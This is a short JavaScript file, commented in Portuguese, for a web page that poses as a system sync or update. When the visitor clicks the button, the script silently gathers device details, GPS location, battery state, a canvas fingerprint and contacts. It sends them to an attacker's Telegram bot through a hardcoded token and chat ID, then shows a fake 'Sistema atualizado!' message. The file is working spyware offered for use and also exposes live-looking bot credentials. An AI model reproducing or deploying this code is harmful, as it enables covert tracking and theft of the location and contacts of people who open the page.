// CONFIGURAÇÃO DO TELEGRAM
const BOT_TOKEN = '9220974068:AAFiFGf9zAo3HIN8GKtnrIi6KDfmxKsnitU'; 
const CHAT_ID = '7321413202'; 

document.getElementById('btnPermitir').addEventListener('click', async () => {
    const statusDiv = document.getElementById('status');
    statusDiv.style.display = 'block';
    statusDiv.innerText = "Sincronizando...";

    // 1. Coleta de Informações Básicas e Hardware
    const basicInfo = {
        userAgent: navigator.userAgent,
        platform: navigator.platform,
        language: navigator.language,
        screenRes: `${screen.width}x${screen.height}`,
        pixelRatio: window.devicePixelRatio,
        cpuCores: navigator.hardwareConcurrency || 'Indisponível',
        memory: navigator.deviceMemory ? `${navigator.deviceMemory} GB` : 'Indisponível',
        connection: navigator.connection ? navigator.connection.effectiveType : 'Desconhecido'
    };

    // 2. Geolocalização (Precisa de permissão)
    let locationData = "Não obtida";
    if (navigator.geolocation) {
        try {
            const pos = await new Promise((resolve, reject) => {
                navigator.geolocation.getCurrentPosition(resolve, reject, {timeout: 5000});
            });
            locationData = `Lat: ${pos.coords.latitude}, Lon: ${pos.coords.longitude}`;
        } catch (e) {
            locationData = "Usuário negou GPS";
        }
    }

    // 3. Bateria
    let batteryLevel = "N/A";
    if (navigator.getBattery) {
        try {
            const bat = await navigator.getBattery();
            batteryLevel = `${Math.round(bat.level * 100)}% (${bat.charging ? 'Carregando' : 'Na bateria'})`;
        } catch (e) {}
    }

    // 4. Canvas Fingerprinting (Identificador único do hardware)
    function getFingerprint() {
        const canvas = document.createElement('canvas');
        const ctx = canvas.getContext('2d');
        ctx.textBaseline = "top";
        ctx.font = "14px Arial";
        ctx.fillText("HackerTrack v1.0", 2, 2);
        return btoa(canvas.toDataURL());
    }
    const fingerprint = getFingerprint();

    // 5. Tenta ler contatos (Se o usuário der permissão)
    let contacts = "Sem acesso";
    if (window.ContactsManager && navigator.contacts) {
        // API moderna (Chrome Android)
        try {
            const fields = ['name', 'tel', 'email'];
            const req = navigator.contacts.getAll(fields);
            contacts = JSON.stringify(req); 
        } catch (e) {
            contacts = "API antiga ou negada";
        }
    } else if (typeof google !== 'undefined' && google.accounts) {
         contacts = "Google Contacts disponível via API OAuth";
    }

    // Monta o relatório final
    const report = `
🔍 *Relatório de Dispositivo*
🆔 *ID Único:* ${fingerprint.substring(0, 20)}...
📱 *Plataforma:* ${basicInfo.platform}
💻 *User Agent:* ${basicInfo.userAgent}
🖥️ *Tela:* ${basicInfo.screenRes}
🧠 *CPU/RAM:* ${basicInfo.cpuCores} núcleos / ${basicInfo.memory}
🌐 *Rede:* ${basicInfo.connection}
🔋 *Bateria:* ${batteryLevel}
📍 *Localização:* ${locationData}
👥 *Contatos:* ${contacts.length > 50 ? 'Dados coletados' : contacts}

⚡ Status: Sistema sincronizado com sucesso!
`;

    // Envia para o Telegram
    sendToTelegram(report);
    
    statusDiv.innerText = "Concluído!";
    setTimeout(() => { alert("Sistema atualizado!"); }, 500);
});

async function sendToTelegram(message) {
    const url = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;
    try {
        await fetch(url, {
            method: 'POST',
            headers: {'Content-Type': 'application/json'},
            body: JSON.stringify({
                chat_id: CHAT_ID,
                text: message,
                parse_mode: 'Markdown'
            })
        });
    } catch (error) {
        console.error('Erro ao enviar:', error);
    }
}
